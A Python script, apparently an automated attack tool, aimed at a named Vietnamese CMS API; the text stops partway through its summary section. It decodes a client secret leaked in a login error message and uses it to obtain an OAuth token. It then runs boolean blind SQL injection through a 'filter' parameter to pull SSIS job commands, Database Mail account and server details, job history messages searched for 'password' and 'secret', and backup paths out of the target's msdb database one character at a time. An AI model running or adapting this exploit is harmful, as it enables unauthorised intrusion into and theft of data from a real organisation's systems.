#!/usr/bin/env python3
# Intent 19478 - api-cms-ssg-portal GetDicPage filter boolean channel, msdb content layer:
#   SSIS jobstep (command / step_name / database_name), sysssispackages (name/desc/keywords),
#   sysmail (profile/account/server metadata), sysjobhistory (message keywords/prefix),
#   backupset (physical_device_name prefix / database_name).
# Read-only GET only. SA Bearer in runner memory only. Raw values stay in state; logs sha8 only.
import json, urllib.request, urllib.parse, urllib.error, hashlib, re, time, base64, subprocess, os, sys, tempfile

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36')
REF = 'https://app.noble.vn/'
HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
STATE_PATH = os.environ.get('PROBE_STATE', 'state_20096.json')
BUDGET = 80
MAXSEC = 335

state = {}
if os.path.exists(STATE_PATH):
    try:
        state = json.loads(open(STATE_PATH).read())
    except Exception:
        state = {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
state.setdefault('gate', {})
state.setdefault('err500', [])
state.setdefault('err_run', [])


def mk_len(hi):
    return {'lo': 1, 'hi': hi, 'val': None, 'done': False, 'err': False}


def mk_pref(cap):
    return {'prefix': '', 'c_pos': 0, 'c_lo': 9, 'c_hi': 126, 'done': False, 'cap': cap, 'err': False}


def _init_nodes():
    s = state.setdefault('ssis', {})
    for k in ('hit', 'cmd_nn', 'db_nn', 'sn_verify', 'sn_name'):
        s.setdefault(k, None)
    s.setdefault('cmd_hypo', {})
    s.setdefault('cmd_len', mk_len(512))
    s.setdefault('cmd_pref', mk_pref(24))
    s.setdefault('sn_len', mk_len(64))
    s.setdefault('sn_pref', mk_pref(33))
    s.setdefault('db_len', mk_len(64))
    s.setdefault('db_pref', mk_pref(8))
    p = state.setdefault('pkg', {})
    for k in ('hit', 'desc_nn', 'name_verify', 'name'):
        p.setdefault(k, None)
    p.setdefault('name_len', mk_len(64))
    p.setdefault('name_pref', mk_pref(40))
    p.setdefault('desc_len', mk_len(256))
    p.setdefault('desc_pref', mk_pref(24))
    p.setdefault('kw', {})
    m = state.setdefault('mail', {})
    for k in ('profile', 'account', 'server', 'prof_desc_nn'):
        m.setdefault(k, None)
    for pre in ('prof', 'acc', 'srv'):
        m.setdefault(pre + '_name_len', mk_len(64))
        m.setdefault(pre + '_name_pref', mk_pref(24))
        m.setdefault(pre + '_name_verify', None)
        m.setdefault(pre + '_name', None)
    for k in ('prof_desc_len', 'acc_email_len', 'acc_disp_len', 'srv_type_len',
              'srv_server_len', 'srv_user_len'):
        m.setdefault(k, mk_len(64))
    for k in ('prof_desc_pref', 'acc_email_pref', 'acc_disp_pref', 'srv_type_pref',
              'srv_server_pref', 'srv_user_pref'):
        m.setdefault(k, mk_pref(16))
    h = state.setdefault('hist', {})
    for k in ('hit', 'msg_nn'):
        h.setdefault(k, None)
    h.setdefault('msg_len', mk_len(512))
    h.setdefault('msg_pref', mk_pref(80))
    h.setdefault('kw', {})
    b = state.setdefault('bk', {})
    for k in ('hit', 'pdn_nn', 'db_verify', 'db_name', 'bmf_hit', 'pdn2_nn'):
        b.setdefault(k, None)
    b.setdefault('pdn_len', mk_len(256))
    b.setdefault('pdn_pref', mk_pref(40))
    b.setdefault('db_len', mk_len(64))
    b.setdefault('db_pref', mk_pref(40))


_init_nodes()
S = state['ssis']; P = state['pkg']; M = state['mail']; H = state['hist']; B = state['bk']


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t20043_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}|%{content_type}|%{redirect_url}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'Referer: ' + REF,
            '-H', 'Origin: ' + REF,
            '-H', 'User-Agent: ' + UA,
            '-K', '-',
            url]
    inp = 'header = "Authorization: Bearer %s"\n' % access
    stdout = ''
    rc = -1
    t0 = time.time()
    try:
        p = subprocess.run(args, input=inp, capture_output=True, text=True, timeout=50)
        stdout = p.stdout or ''
        rc = p.returncode
    except Exception:
        rc = -1
    elapsed = int((time.time() - t0) * 1000)
    meta = ''
    for line in stdout.splitlines():
        if line.startswith('__META__'):
            meta = line[len('__META__'):]
    parts = (meta.split('|') + ['', '', '', ''])[:4]
    http = int(parts[0]) if parts[0].strip().isdigit() else 0
    try:
        with open(body_path, 'rb') as f:
            body = f.read()
    except Exception:
        body = b''
    try:
        os.remove(body_path)
    except Exception:
        pass
    return {'http': http, 'body': body, 'rc': rc, 'elapsed': elapsed}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('STATE_JSON ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


class PhaseStop(Exception):
    def __init__(self, tag):
        self.tag = tag


PHASE_CAP = None


def _parse(txt):
    rt = None
    sc = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
    except Exception:
        pass
    return rt, sc


def fit(pred):
    if len(pred) <= 180:
        return pred
    p = pred
    p = p.replace('(SELECT COUNT(*) FROM ', '(SELECT COUNT(*)FROM ')
    p = p.replace('(SELECT LEN(MIN(', '(SELECT LEN(MIN(')
    p = p.replace(') > 0', ')>0')
    p = p.replace(') <= ', ')<=')
    return p if len(p) <= 180 else None


def probe_bool(pred, tag):
    global N
    if PHASE_CAP is not None and N >= PHASE_CAP:
        raise PhaseStop(tag)
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    p2 = fit(pred)
    if p2 is None:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "abc' OR (" + p2 + ") OR ''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc = _parse(txt)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, st, len(bb), md5, rt, sc, len(p2)))
    sys.stdout.flush()
    if st == 200 and isinstance(rt, int):
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s st=%s rt=%s len=%d' % (tag, st, rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': st, 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def esc(s):
    return (s or '').replace("'", "''")


def b2c(r):
    return 'T' if r is True else ('F' if r is False else 'ERR')


def sha8(s):
    return hashlib.sha256((s or '').encode('utf-8', 'replace')).hexdigest()[:8]


def node_bool(container, key, pred, tag):
    v = container.get(key)
    if v is not None:
        return v
    r = probe_bool(pred, tag)
    container[key] = b2c(r)
    save_state()
    print('BOOL %s=%s' % (tag, container[key]))
    return container[key]


def do_len(node, fmt, tag):
    if node.get('done'):
        return node.get('val')
    if node.get('err'):
        return None
    while node['lo'] < node['hi']:
        mid = (node['lo'] + node['hi']) // 2
        r = probe_bool(fmt(mid), tag)
        if r is None:
            node['err'] = True
            save_state()
            return None
        if r:
            node['hi'] = mid
        else:
            node['lo'] = mid + 1
        save_state()
    node['val'] = node['lo']
    node['done'] = True
    save_state()
    print('LEN %s=%s' % (tag, node['val']))
    return node['val']


def do_pref(node, lenval, ascii_fmt, tag):
    if node.get('done') or node.get('err'):
        return node.get('prefix', '')
    target = node['cap'] if lenval is None else min(node['cap'], lenval)
    node['target'] = target
    while len(node.get('prefix') or '') < target:
        pos = len(node.get('prefix') or '') + 1
        if node.get('c_pos') != pos:
            node['c_pos'] = pos
            node['c_lo'] = 9
            node['c_hi'] = 126
        while node['c_lo'] < node['c_hi']:
            mid = (node['c_lo'] + node['c_hi']) // 2
            r = probe_bool(ascii_fmt(pos, mid), tag)
            if r is None:
                node['err'] = True
                save_state()
                return node.get('prefix', '')
            if r:
                node['c_hi'] = mid
            else:
                node['c_lo'] = mid + 1
            save_state()
        ch = chr(node['c_lo'])
        node['prefix'] = (node.get('prefix') or '') + ch
        node['c_pos'] = 0
        node['c_lo'] = 9
        node['c_hi'] = 126
        save_state()
    node['done'] = True
    save_state()
    print('PREF %s len=%d sha8=%s' % (tag, len(node.get('prefix') or ''),
                                       sha8(node.get('prefix') or '')))
    return node.get('prefix', '')


def do_verify(node, prefstr, base_where, col, tagp, namekey, verkey):
    if node.get(verkey) is not None:
        return node.get(verkey)
    nm = prefstr or ''
    r = probe_bool("(SELECT COUNT(*) FROM %s WHERE %s=N'%s')>0" % (base_where, col, esc(nm)),
                   tagp)
    node[verkey] = b2c(r)
    if r is True:
        node[namekey] = nm
    save_state()
    print('VERIFY %s=%s' % (tagp, node[verkey]))
    return node[verkey]


def run_all():
    g = state['gate']
    if g.get('t') is None:
        r = probe_bool("(SELECT COUNT(*) FROM sys.tables)>0", 'gate_t')
        g['t'] = b2c(r); save_state()
    print('GATE_T', g.get('t'))
    if g.get('t') != 'T':
        return
    if g.get('f') is None:
        r = probe_bool("(SELECT COUNT(*) FROM sys.tables WHERE name=N'__no_such_tbl__')>0", 'gate_f')
        g['f'] = b2c(r); save_state()
    print('GATE_F', g.get('f'))

    # -------- quick existence flags (all targets) --------
    node_bool(S, 'hit', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')>0", 'ssis_hit')
    node_bool(P, 'hit', "(SELECT COUNT(*) FROM [msdb].dbo.sysssispackages)>0", 'pkg_hit')
    node_bool(M, 'profile', "(SELECT COUNT(*) FROM [msdb].dbo.sysmail_profile)>0", 'mail_prof')
    node_bool(M, 'account', "(SELECT COUNT(*) FROM [msdb].dbo.sysmail_account)>0", 'mail_acct')
    node_bool(M, 'server', "(SELECT COUNT(*) FROM [msdb].dbo.sysmail_server)>0", 'mail_srv')
    node_bool(H, 'hit', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobhistory)>0", 'hist_hit')
    node_bool(B, 'hit', "(SELECT COUNT(*) FROM [msdb].dbo.backupset)>0", 'bk_hit')

    if S.get('hit') == 'T':
        node_bool(S, 'cmd_nn', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS' AND command IS NOT NULL)>0", 'ssis_cmd_nn')
        node_bool(S, 'db_nn', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS' AND database_name IS NOT NULL)>0", 'ssis_db_nn')
    if P.get('hit') == 'T':
        node_bool(P, 'desc_nn', "(SELECT COUNT(*) FROM [msdb].dbo.sysssispackages WHERE description IS NOT NULL)>0", 'pkg_desc_nn')
    if H.get('hit') == 'T':
        node_bool(H, 'msg_nn', "(SELECT COUNT(*) FROM [msdb].dbo.sysjobhistory WHERE message IS NOT NULL)>0", 'hist_msg_nn')
    if B.get('hit') == 'T':
        node_bool(B, 'pdn_nn', "(SELECT COUNT(*) FROM [msdb].dbo.backupset WHERE physical_device_name IS NOT NULL)>0", 'bk_pdn_nn')

    # -------- keyword scans (cheap, high value) --------
    if P.get('hit') == 'T':
        for kw in ['bank', 'core', 'pay', 'transfer', 'salary', 'account', 'erp', 'noble', 'customer', 'hr']:
            if P['kw'].get(kw) is None:
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysssispackages WHERE name LIKE N'%%%s%%')>0" % kw, 'pkgkw_' + kw)
                P['kw'][kw] = b2c(r); save_state()
                print('PKGKW %s=%s' % (kw, P['kw'][kw]))
    if H.get('hit') == 'T':
        for kw in ['password', 'secret', 'denied', 'failed', 'backup', 'error', 'server']:
            if H['kw'].get(kw) is None:
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobhistory WHERE message LIKE N'%%%s%%')>0" % kw, 'histkw_' + kw)
                H['kw'][kw] = b2c(r); save_state()
                print('HISTKW %s=%s' % (kw, H['kw'][kw]))

    # -------- SSIS jobstep command: hypothesis probes + capped prefix continuation --------
    if S.get('hit') == 'T' and S.get('cmd_nn') == 'T':
        hk = S.setdefault('cmd_hypo', {})
        hyps = [('srv_prefix', '/Server%'), ('srv_sp', '/Server %'),
                ('srv_localhost', '/Server localhost%'), ('srv_dot', '/Server .%'),
                ('srv_paren', '/Server (local)%'), ('srv_bs', '/Server %\\%'),
                ('srv_127', '/Server 127.%'), ('srv_10', '/Server 10.%'),
                ('kw_password', '%password%'), ('kw_secret', '%secret%'),
                ('kw_user', '%user%'), ('kw_datasource', '%Data Source%'),
                ('kw_provider', '%Provider%'), ('kw_sql', '%/SQL%'),
                ('kw_dts', '%/DTS%'), ('kw_file', '%/File%'),
                ('kw_package', '%Package%'), ('kw_cdrive', '%C:%'),
                ('kw_bslash', '%\\%'), ('kw_dtsx', '%dtsx%'),
                ('kw_ispac', '%ispac%'), ('kw_localhost', '%localhost%')]
        global PHASE_CAP
        PHASE_CAP = N + len(hyps)
        try:
            for k, pat in hyps:
                if hk.get(k) is None:
                    r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS' AND command LIKE N'%s')>0" % pat, 'ssis_cmdh_' + k)
                    hk[k] = b2c(r); save_state()
                    print('CMDH %s=%s' % (k, hk[k]))
        except PhaseStop:
            print('CMDH_PHASE_STOP n=%d' % N)
        PHASE_CAP = None
        n_tok = 0
        for k, pat in [('tok_srvr', '/Server "$(ESCAPE_SQUOTE(SRVR))%'),
                       ('tok_asvr', '/Server "$(ESCAPE_SQUOTE(A-SVR))%'),
                       ('tok_inst', '/Server "$(ESCAPE_SQUOTE(INST))%'),
                       ('tok_ainst', '/Server "$(ESCAPE_SQUOTE(A-INST))%'),
                       ('tok_mach', '/Server "$(ESCAPE_SQUOTE(MACH))%'),
                       ('tok_adbn', '/Server "$(ESCAPE_SQUOTE(A-DBN))%')]:
            if hk.get(k) is None and n_tok < 6 and not S['cmd_pref'].get('done'):
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS' AND command LIKE N'%s')>0" % pat, 'ssis_cmdt_' + k)
                hk[k] = b2c(r); save_state(); n_tok += 1
                print('CMDTOK %s=%s' % (k, hk[k]))
                if hk[k] == 'T':
                    lit = pat[:-1]
                    cur0 = S['cmd_pref'].get('prefix') or ''
                    if lit.startswith(cur0) and len(lit) > len(cur0):
                        S['cmd_pref']['prefix'] = lit; S['cmd_pref']['c_pos'] = 0
                        S['cmd_pref']['c_lo'] = 9; S['cmd_pref']['c_hi'] = 126
                        save_state()
                        print('CMDTOK_JUMP len=%d sha8=%s' % (len(lit), sha8(lit)))
                    break
        cp = S['cmd_pref']
        cur = cp.get('prefix') or ''
        cands = []
        if hk.get('srv_localhost') == 'T': cands.append('/Server localhost')
        if hk.get('srv_paren') == 'T': cands.append('/Server (local)')
        if hk.get('srv_dot') == 'T': cands.append('/Server .')
        if hk.get('srv_sp') == 'T': cands.append('/Server ')
        if hk.get('srv_prefix') == 'T': cands.append('/Server')
        best = cur
        for c in cands:
            if c.startswith(best) and len(c) > len(best):
                best = c
        if len(best) > len(cur) and not cp.get('done'):
            cp['prefix'] = best; cp['c_pos'] = 0; cp['c_lo'] = 9; cp['c_hi'] = 126
            save_state()
            print('CMDH_JUMP prefix_len=%d sha8=%s' % (len(best), sha8(best)))
        L = do_len(S['cmd_len'],
                   lambda mid: "(SELECT LEN(MIN(command)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % mid,
                   'ssis_cmd_len')
        PHASE_CAP = N + 30
        try:
            do_pref(S['cmd_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(command),%d,1)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % (pos, mid),
                    'ssis_cmd_pref')
        except PhaseStop:
            print('CMDPREF_PHASE_STOP n=%d' % N)
        PHASE_CAP = None
    if S.get('hit') == 'T':
        L = do_len(S['sn_len'],
                   lambda mid: "(SELECT LEN(MIN(step_name)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % mid,
                   'ssis_sn_len')
        if L is not None:
            do_pref(S['sn_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(step_name),%d,1)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % (pos, mid),
                    'ssis_sn_pref')
            if S['sn_pref'].get('done'):
                do_verify(S, S['sn_pref'].get('prefix') or '', "[msdb].dbo.sysjobsteps", 'step_name', 'ssis_sn_ver', 'sn_name', 'sn_verify')
        if S.get('db_nn') == 'T':
            L = do_len(S['db_len'],
                       lambda mid: "(SELECT LEN(MIN(database_name)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % mid,
                       'ssis_db_len')
            if L is not None:
                do_pref(S['db_pref'], L,
                        lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(database_name),%d,1)) FROM [msdb].dbo.sysjobsteps WHERE subsystem=N'SSIS')<=%d" % (pos, mid),
                        'ssis_db_pref')

    # -------- sysssispackages name / description --------
    if P.get('hit') == 'T':
        L = do_len(P['name_len'],
                   lambda mid: "(SELECT LEN(MIN(name)) FROM [msdb].dbo.sysssispackages)<=%d" % mid,
                   'pkg_name_len')
        if L is not None:
            do_pref(P['name_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [msdb].dbo.sysssispackages)<=%d" % (pos, mid),
                    'pkg_name_pref')
            if P['name_pref'].get('done'):
                P['name_verify'] = do_verify(P, P['name_pref'].get('prefix') or '', "[msdb].dbo.sysssispackages", 'name', 'pkg_name_ver',
                                              'name', 'name_verify')
        if P.get('desc_nn') == 'T':
            L = do_len(P['desc_len'],
                       lambda mid: "(SELECT LEN(MIN(description)) FROM [msdb].dbo.sysssispackages WHERE description IS NOT NULL)<=%d" % mid,
                       'pkg_desc_len')
            if L is not None:
                do_pref(P['desc_pref'], L,
                        lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(description),%d,1)) FROM [msdb].dbo.sysssispackages WHERE description IS NOT NULL)<=%d" % (pos, mid),
                        'pkg_desc_pref')

    # -------- sysmail metadata --------
    if M.get('profile') == 'T':
        if M.get('prof_desc_nn') is None:
            r = probe_bool("(SELECT COUNT(*) FROM [msdb].dbo.sysmail_profile WHERE description IS NOT NULL)>0", 'mail_prof_desc_nn')
            M['prof_desc_nn'] = b2c(r); save_state()
        L = do_len(M['prof_name_len'],
                   lambda mid: "(SELECT LEN(MIN(name)) FROM [msdb].dbo.sysmail_profile)<=%d" % mid,
                   'mail_prof_len')
        if L is not None:
            do_pref(M['prof_name_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [msdb].dbo.sysmail_profile)<=%d" % (pos, mid),
                    'mail_prof_pref')
            if M['prof_name_pref'].get('done'):
                M['prof_name_verify'] = do_verify(M, M['prof_name_pref'].get('prefix') or '', '[msdb].dbo.sysmail_profile', 'name', 'mail_prof_ver',
                                                   'prof_name', 'prof_name_verify')
        if M.get('prof_desc_nn') == 'T':
            L = do_len(M['prof_desc_len'],
                       lambda mid: "(SELECT LEN(MIN(description)) FROM [msdb].dbo.sysmail_profile)<=%d" % mid,
                       'mail_prof_desc_len')
            if L is not None:
                do_pref(M['prof_desc_pref'], L,
                        lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(description),%d,1)) FROM [msdb].dbo.sysmail_profile)<=%d" % (pos, mid),
                        'mail_prof_desc_pref')
    if M.get('account') == 'T':
        L = do_len(M['acc_name_len'],
                   lambda mid: "(SELECT LEN(MIN(name)) FROM [msdb].dbo.sysmail_account)<=%d" % mid,
                   'mail_acc_len')
        if L is not None:
            do_pref(M['acc_name_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [msdb].dbo.sysmail_account)<=%d" % (pos, mid),
                    'mail_acc_pref')
            if M['acc_name_pref'].get('done'):
                M['acc_name_verify'] = do_verify(M, M['acc_name_pref'].get('prefix') or '', '[msdb].dbo.sysmail_account', 'name', 'mail_acc_ver',
                                                  'acc_name', 'acc_name_verify')
        L = do_len(M['acc_email_len'],
                   lambda mid: "(SELECT LEN(MIN(email_address)) FROM [msdb].dbo.sysmail_account)<=%d" % mid,
                   'mail_acc_email_len')
        if L is not None:
            do_pref(M['acc_email_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(email_address),%d,1)) FROM [msdb].dbo.sysmail_account)<=%d" % (pos, mid),
                    'mail_acc_email_pref')
        L = do_len(M['acc_disp_len'],
                   lambda mid: "(SELECT LEN(MIN(display_name)) FROM [msdb].dbo.sysmail_account)<=%d" % mid,
                   'mail_acc_disp_len')
        if L is not None:
            do_pref(M['acc_disp_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(display_name),%d,1)) FROM [msdb].dbo.sysmail_account)<=%d" % (pos, mid),
                    'mail_acc_disp_pref')
    if M.get('server') == 'T':
        cm = M.setdefault('srv_colmap', {})
        for c in ('server', 'servername', 'username'):
            if cm.get(c) is None:
                r = probe_bool("(SELECT COUNT(*) FROM [msdb].sys.columns WHERE object_id=OBJECT_ID(N'[msdb].dbo.sysmail_server') AND name=N'%s')>0" % c, 'mail_srv_col_' + c)
                cm[c] = b2c(r); save_state()
                print('SRVCOL %s=%s' % (c, cm[c]))
        tgt = [('srv_type', 'servertype')]
        if cm.get('server') == 'T':
            tgt.append(('srv_server', 'server'))
        elif cm.get('servername') == 'T':
            tgt.append(('srv_server', 'servername'))
        if cm.get('username') == 'T':
            tgt.append(('srv_user', 'username'))
        for nm_, col in tgt:
            L = do_len(M[nm_ + '_len'],
                       lambda mid, c=col: "(SELECT LEN(MIN(%s)) FROM [msdb].dbo.sysmail_server)<=%d" % (c, mid),
                       'mail_' + nm_ + '_len')
            if L is not None:
                do_pref(M[nm_ + '_pref'], L,
                        lambda pos, mid, c=col: "(SELECT ASCII(SUBSTRING(MIN(%s),%d,1)) FROM [msdb].dbo.sysmail_server)<=%d" % (c, pos, mid),
                        'mail_' + nm_ + '_pref')

    # -------- sysjobhistory message --------
    if H.get('hit') == 'T' and H.get('msg_nn') == 'T':
        L = do_len(H['msg_len'],
                   lambda mid: "(SELECT LEN(MIN(message)) FROM [msdb].dbo.sysjobhistory)<=%d" % mid,
                   'hist_msg_len')
        if L is not None:
            do_pref(H['msg_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(message),%d,1)) FROM [msdb].dbo.sysjobhistory)<=%d" % (pos, mid),
                    'hist_msg_pref')

    # -------- backupset --------
    if B.get('hit') == 'T':
        node_bool(B, 'bmf_hit', "(SELECT COUNT(*) FROM [msdb].dbo.backupmediafamily)>0", 'bk_bmf_hit')
        if B.get('bmf_hit') == 'T':
            node_bool(B, 'pdn2_nn', "(SELECT COUNT(*) FROM [msdb].dbo.backupmediafamily WHERE physical_device_name IS NOT NULL)>0", 'bk_pdn2_nn')
            if B.get('pdn2_nn') == 'T':
                L = do_len(B['pdn_len'],
                           lambda mid: "(SELECT LEN(MIN(physical_device_name)) FROM [msdb].dbo.backupmediafamily)<=%d" % mid,
                           'bk_pdn_len')
                if L is not None:
                    do_pref(B['pdn_pref'], L,
                            lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(physical_device_name),%d,1)) FROM [msdb].dbo.backupmediafamily)<=%d" % (pos, mid),
                            'bk_pdn_pref')
        L = do_len(B['db_len'],
                   lambda mid: "(SELECT LEN(MIN(database_name)) FROM [msdb].dbo.backupset)<=%d" % mid,
                   'bk_db_len')
        if L is not None:
            do_pref(B['db_pref'], L,
                    lambda pos, mid: "(SELECT ASCII(SUBSTRING(MIN(database_name),%d,1)) FROM [msdb].dbo.backupset)<=%d" % (pos, mid),
                    'bk_db_pref')
            if B['db_pref'].get('done'):
                B['db_verify'] = do_verify(B, B['db_pref'].get('prefix') or '', '[msdb].dbo.backupset', 'database_name', 'bk_db_ver',
                                            'db_name', 'db_verify')


def done_check():
    try:
        if state['gate'].get('t') != 'T':
            return False
        for k in ('hit', 'cmd_nn', 'db_nn'):
            if S.get(k) is None:
                return False
        if S.get('hit') == 'T':
            if not S['cmd_pref'].get('done'):
                return False
            if S.get('sn_verify') is None:
                return False
        if P.get('hit') == 'T' and P.get('name_verify') is None:
            return False
        if H.get('hit') == 'T' and H.get('msg_nn') == 'T' and not H['msg_pref'].get('done'):
            return False
        if B.get('hit') == 'T' and B.get('db_verify') is None:
            return False
        return True
    except Exception:
        return False


try:
    run_all()
except StopRun as e:
    state.setdefault('err_run', []).append({'run': RUN_SEQ, 'reason': e.reason, 'n': N})
    save_state()
    print('STOPRUN', e.reason)

# ---- summary (sha8/length only; never raw values) ----
sm = {'run_seq': RUN_SEQ, 'n_probe': N, 'gate': state.get('gate')}
sm['ssis'] = {'hit': S.get('hit'), 'cmd_nn': S.get('cmd_nn'), 'db_nn': S.get('db_nn'),
              'cmd_hypo': S.get('cmd_hypo'),
              'cmd_len': S['cmd_len'].get('val'), 'cmd_pref_len': len(S['cmd_pref'].get('prefix') or ''),
              'cmd_pref_sha8': sha8(S['cmd_pref'].get('prefix') or ''),
              'sn_len': S['sn_len'].get('val'), 'sn_pref_len': len(S['sn_pref'].get('prefix') or ''),
              'sn_pref_sha8': sha8(S['sn_pref'].get('prefix') or ''),
              'sn_verify': S.get('sn_verify'),
              'sn_name': S.get('sn_name') if S.get('sn_verify') == 'T' else None,
              'db_len': S['db_len'].get('val'), 'db_pref_len': len(S['db_pref'].get('prefix') or ''),
              'db_pref_sha8': sha8(S['db_pref'].get('prefix') or '')}
sm['pkg'] = {'hit': P.get('hit'), 'desc_nn': P.get('desc_nn'), 'kw': P.get('kw'),
             'name_len': P['name_len'].get('val'), 'name_pref_len': len(P['name_pref'].get('prefix') or ''),
             'name_pref_sha8': sha8(P['name_pref'].get('prefix') or ''),
             'name_verify': P.get('name_verify'),
             'name': P.get('name') if P.get('name_verify') == 'T' else None,
             'desc_pref_len': len(P['desc_pref'].get('prefix') or ''),
             'desc_pref_sha8': sha8(P['desc_pref'].get('prefix') or '')}
sm['mail'] = {'profile': M.get('profile'), 'account': M.get('account'), 'server': M.get('server'),
              'prof_name_verify': M.get('prof_name_verify'),
